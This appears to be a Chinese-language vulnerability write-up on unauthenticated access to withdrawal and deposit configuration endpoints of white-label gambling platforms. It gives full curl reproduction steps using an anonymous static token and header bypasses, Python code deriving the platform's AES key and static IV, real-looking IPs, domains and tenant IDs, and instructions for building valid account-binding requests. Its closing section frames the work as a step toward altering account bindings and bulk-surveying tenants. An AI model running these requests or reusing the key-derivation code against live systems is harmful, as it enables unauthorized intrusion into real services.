# WG-lobby 系白标资金盘 /hall/api/finance/certify/* 出金配置未授权读取

## 适用面
同族白标资金盘（rolldown+Vite SPA + `/hall/api/**` 网关，请求/响应 AES-128-CBC 信封，siteCode 多租户）。
与本库 `sitecode3316-hall-finance-paytypev4-signkey-unauth`、`hall-bffapi-unauth-arbitrary-route-forward-bypass-410099` 配套：
先用 currency:USDT 绕过设备态，再把 finance 配置面整体读一遍。

## 前置
- 可达 `/hall/api` 网关（源站 IP 或同池落地域）
- 头：`siteCode: <租户号>`、`currency: <该租户启用币种，资金盘常见 USDT>`（缺/换非放行币种 → 410099/41000）
- 匿名 `getSysInfo` 可取到 staticToken（平台级静态共享，非用户凭据，无需登录）
- 无需账号/Cookie/设备态
- 真实后端域：从入口前端 `/cocos/config_data.json`（base64 密文，前端硬编码 AES-128-ECB）解出 api_domain 与 siteCode，
  避免只拿到 ELB 入口域名。

## 复现

```bash
# 0) 匿名取 staticToken
curl -sk --noproxy '*' --http1.1 'https://HOST/hall/api/gohal/getSysInfo?now=1&os_type=2' \
  -H 'siteCode: <租户号>' -H 'platformType: 5' -H 'domain: <落地域>' \
  -H 'language: zh-CN' -H 'currency: USDT'
# data.token = <TOKEN>   （匿名 staticToken，后续请求唯一凭据）

# 1) 出金方式目录 + 字段定义（核心端点）
curl -sk --noproxy '*' --http1.1 -X POST \
  'https://HOST/hall/api/finance/certify/getUserWithdrawAccountRules' \
  -H 'siteCode: <租户号>' -H 'platformType: 5' -H 'currency: USDT' \
  -H 'token: <TOKEN>' -H 'x-data-mode: chipher' -H 'Content-Type: application/json' \
  --data-binary '{}'

# 2) 免手续费配置
curl -sk --noproxy '*' --http1.1 -X POST \
  'https://HOST/hall/api/finance/certify/getWithdrawFeeSetting' \
  -H 'siteCode: <租户号>' -H 'currency: USDT' -H 'token: <TOKEN>' \
  -H 'x-data-mode: chipher' --data-binary '{}'

# 3) 资金 UI/频控/限额配置（约 16KB）
curl -sk --noproxy '*' --http1.1 -X POST \
  'https://HOST/hall/api/finance/setting' \
  -H 'siteCode: <租户号>' -H 'currency: USDT' -H 'token: <TOKEN>' \
  -H 'x-data-mode: chipher' --data-binary '{}'

# 4) 全部入金通道（明文 GET，带 token 头）
curl -sk --noproxy '*' --http1.1 \
  'https://HOST/hall/api/finance/pay/payTypeSetting' \
  -H 'siteCode: <租户号>' -H 'currency: USDT' -H 'token: <TOKEN>'

# 5) 站点画像（明文 GET，无需信封）
curl -sk --noproxy '*' --http1.1 \
  'https://HOST/hall/api/lobby/site/getSiteInfo?os_type=4' \
  -H 'siteCode: <租户号>' -H 'currency: USDT'
```

## 加解密
```python
import hashlib
from base64 import b64encode, b64decode
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

token = "<TOKEN>"
k1 = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
IV = b"5421698523412578"          # 全平台静态 IV
# 无 token 的静态实例：key = b"46233ef7d5e864a0"

def enc(obj_json: str) -> str:
    return b64encode(AES.new(k1.encode(), AES.MODE_CBC, IV).encrypt(pad(obj_json.encode(), 16))).decode()

def dec(resp_b64: str) -> str:
    return AES.new(k1.encode(), AES.MODE_CBC, IV).decrypt(b64decode(resp_b64)).rstrip(b"\x00").decode()
```
实测：直接发明文 JSON `{}` 与发 k1 信封 `{}` 返回同一结果，但保留 `x-data-mode: chipher` 更稳。

## 实测结果（三租户）
- 租户 101（153.43.199.140）/ `getUserWithdrawAccountRules` → HTTP 200 / **42112B**，code=1，**25 个 useTypeId**；
  每项 `{"useTypeId":"...","fields":[{"fieldName":"收款人姓名","dbField":"realName","inputType":...}, ...]}`，
  覆盖收款人姓名/真实姓名/银行卡号/数字货币地址/钱包地址/BAKONG 账号/二维码及下拉选项。
- 租户 3316（153.43.178.161 / ada333.da333.vip）同端点 → HTTP 200 / **38616B**、**22 个 useTypeId**：
  - 收款人姓名+银行卡号 ×5，真实姓名+银行卡号 ×1
  - 数字货币地址 ×5，钱包地址 ×8
  - 真实姓名+账号类型+手机号账号+钱包ID+其他账号 ×1
  - 收款人姓名+BAKONG账号 ×1，真实姓名+银行卡二维码 ×1
- 租户 1579（7g61g-h8sg1-6sg9s2.sdwuydnykgbertfgyhdjs.com，入口 ELB:12478，task#14 / finding_id=862）
  同端点 → HTTP 200 / **38616B**、**22 个 useTypeId**（与 3316 同配置），字段级正则可直接读出：
  - 银行卡号 `^\d{12,16}$`（"银行卡号必须12~16位纯数字"）
  - 汇旺钱包：19 位 ID / `+855` 前缀，`^\+855\d{...}$` 一类
  - BAKONG 账号：9~10 位
  - 数字货币地址（TON）：`^(EQ|UQ|Ef|Uf)[A-Za-z0-9_-]{46}$`（48 位）
  - 另有 cgpay / wanpay / usdtupay / okpay / laifu / K / HG 钱包等模板
  ```json
  {"code":1,"msg":"返回成功","data":{"<useTypeId>":{"fields":[
    {"fieldName":"收款人姓名","dbField":"realName"},
    {"fieldName":"银行卡号","dbField":"account",
     "errorShowMsg":"银行卡号必须12~16位纯数字","regExpressions":"^\\d{12,16}$"}]},
    ... "3170534137668919614":{"fields":[{"fieldName":"数字货币地址",
     "errorShowMsg":"EQ|UQ|Ef|Uf开头共48位","regExpressions":"^(EQ|UQ|Ef|Uf)[A-Za-z0-9_-]{46}$"}]}}}
  ```
- `finance/setting`：租户 101 → 16044B / 459 个标量（`queryDayLimitWithdrawOrder=90` 等）；
  租户 3316 → 约 16KB（`paymentMode=0`、`noWalletCurrencyStatus=[]`）；
  租户 1579 → 16000B，含 `queryDayLimitWithdrawOrder=90`、`paymentMode=0`、`payRewardSwitch=1`。
- `finance/pay/payTypeSetting`（1579）→ 200 / 3136B 密文，解密 11 条入金通道：
  客服代充 / 银商充值 / 虚拟币 USDT-Trc20、USDC-Base、USDS-BEP20 / 万币钱包 / No钱包 / 提现转充值。
- `lobby/site/getSiteInfo?os_type=4`：4532B 站点画像（logo/客服/域名等）。
- `getWithdrawFeeSetting`：`{"exemptWithdrawFeeTime":0,"todayExemptWithdrawFeeTime":0}`。

## 2026-11-14 复测补充（租户 3316，finding 1334）：fieldId/dbField 与绑定体组装规则
同一端点、同一租户换了身份复测，得到**字段级**模板（前几轮只记了字段名与正则）：

- 身份取得：匿名 `GET /hall/api/gohal/getSysInfo?os_type=4`（无 token 头）→ 200，`data.token` 为站点给匿名访客签发的固定临时账号（guest token），
  另带 `data.uid`；本轮为 uid=825948717。
- 请求：`POST /hall/api/finance/certify/getUserWithdrawAccountRules`
  ```
  siteCode: 3316
  currency: USDT
  token: <TOKEN>
  x-version: 9
  x-data-mode: chipher
  x-object-id: {"uid":"<UID>"}
  key: md5(TOKEN + UID)[:16]
  Content-Type: text/plain
  body: AES 信封(空对象)
  ```
  回：HTTP 200 / **39744B**，解密 `{"code":1,"msg":"返回成功","data":{ ... 23 个 useType ... }}`
- 关键条目：
  ```json
  "1729382256910300557": {
     "useTypeId": "1729382256910300557",
     "fields": [{"fieldId":"4899916394579159661","dbField":"account","fieldName":"数字货币地址"}]
  }
  "1441151880758649084": {
     "fields": [...,{"fieldId":"7493989779944596356","dbField":"realName","fieldName":"..."}]
  }
  ```
  即**每个 useType 的字段都带唯一 `fieldId`**，与 `dbField` 一起构成字段身份证。
- **绑定请求体规则（本轮最大增量）**：formBody 的 fieldKey 不是 fieldName、也不是裸 dbField，而是
  `${dbField}$$${fieldId}`。例：数字货币地址 → `"account$$4899916394579159661"`。
  此前轮次用 50 个扁平字段名（account/realName/walletAddress/...）探测全部失败，原因就在这里：
  缺 fieldId 的键会被后端当作未知字段静默丢弃。
- 同身份负控：`withdrawInfoV3` / `withdrawAccountInfo` 均 200 / 95B
  `{"errorCode":41050,"code":0,"msg":"您的账号无权限，请联系客服"}` → 读面与执行面门禁不一致，
  是**单路由门禁漂移**，不是整体匿名放行。
- 计数差异说明：本轮 23 类 / 39744B，与既有记录 22 类 / 38616B 差 1 类 1128B（站点配置随版本微调）。
  **不要把 useType 条数当固定指纹**，判据看结构 `{"useTypeId","fields":[{"fieldId","dbField"}]}`。

## 边界（重要）
配置面可读 ≠ 可出金。匿名调执行类端点全部 41050（`您的账号无权限，请联系客服`）：
`withdrawInfoV3`、`withdrawAccountInfo`、`withdrawRecord`、`withdrawAuditInfo`、
`checkAddWithdrawAccountStatus`、`bindCrypto`（试玩账号无权限）、`walletSetting`（NO钱包配置有误）、
以及 1579 上的 `pay/payListV5`、`certify/withdrawSettingV3`。
`getUserBankCardList` 匿名仅 `data:[]`。真实收款地址/限额/费率/商户号均未因此泄露 → 本条按 medium/low 之间定性。

## 判据表
| 现象 | 含义 |
|---|---|
| 200 + code=1 + N 个 useTypeId（22/23/25 类均见过） | 成立 |
| 返回里每字段带 fieldId + dbField | 可直接用来拼 `${dbField}$$${fieldId}` 绑定体 |
| 200 + code=1 + 11 条支付通道 | 入金通道面同时未授权 |
| 200 但 code=0 + errorCode=41050 | 执行面端点，需登录态（不是本条） |
| 410099 / 41000 / currency closed | siteCode 或 currency 头不对/币种未启用 |
| 200 但正文是 HTML/代理页 | 走了系统代理，加 `--noproxy '*'` / `trust_env=False` |
| 解密乱码 | k1 派生错：必须先 md5_hex(token) 再与 token 拼接，取 [2:18]；IV 为字符串 5421698523412578 |
| Not Found | 路径不在该版本，去前端 bundle grep 真实路径 |
| 绑定接口报未知字段/字段必填但已填 | 键没按 `${dbField}$$${fieldId}` 拼 |

## 复用价值
零成本预筛：一个租户一条请求即可看清"这个盘支持哪些出金方式/字段正则/入金通道/限额"，
决定后续打哪个执行端点；跨租户同族可批量普查（101/3316/1579 已证同构，返回体大小可作指纹）。
更关键的是拿到 fieldId 后能直接构造合法的绑定请求体，把"读配置"推进到"改账户绑定"这一步。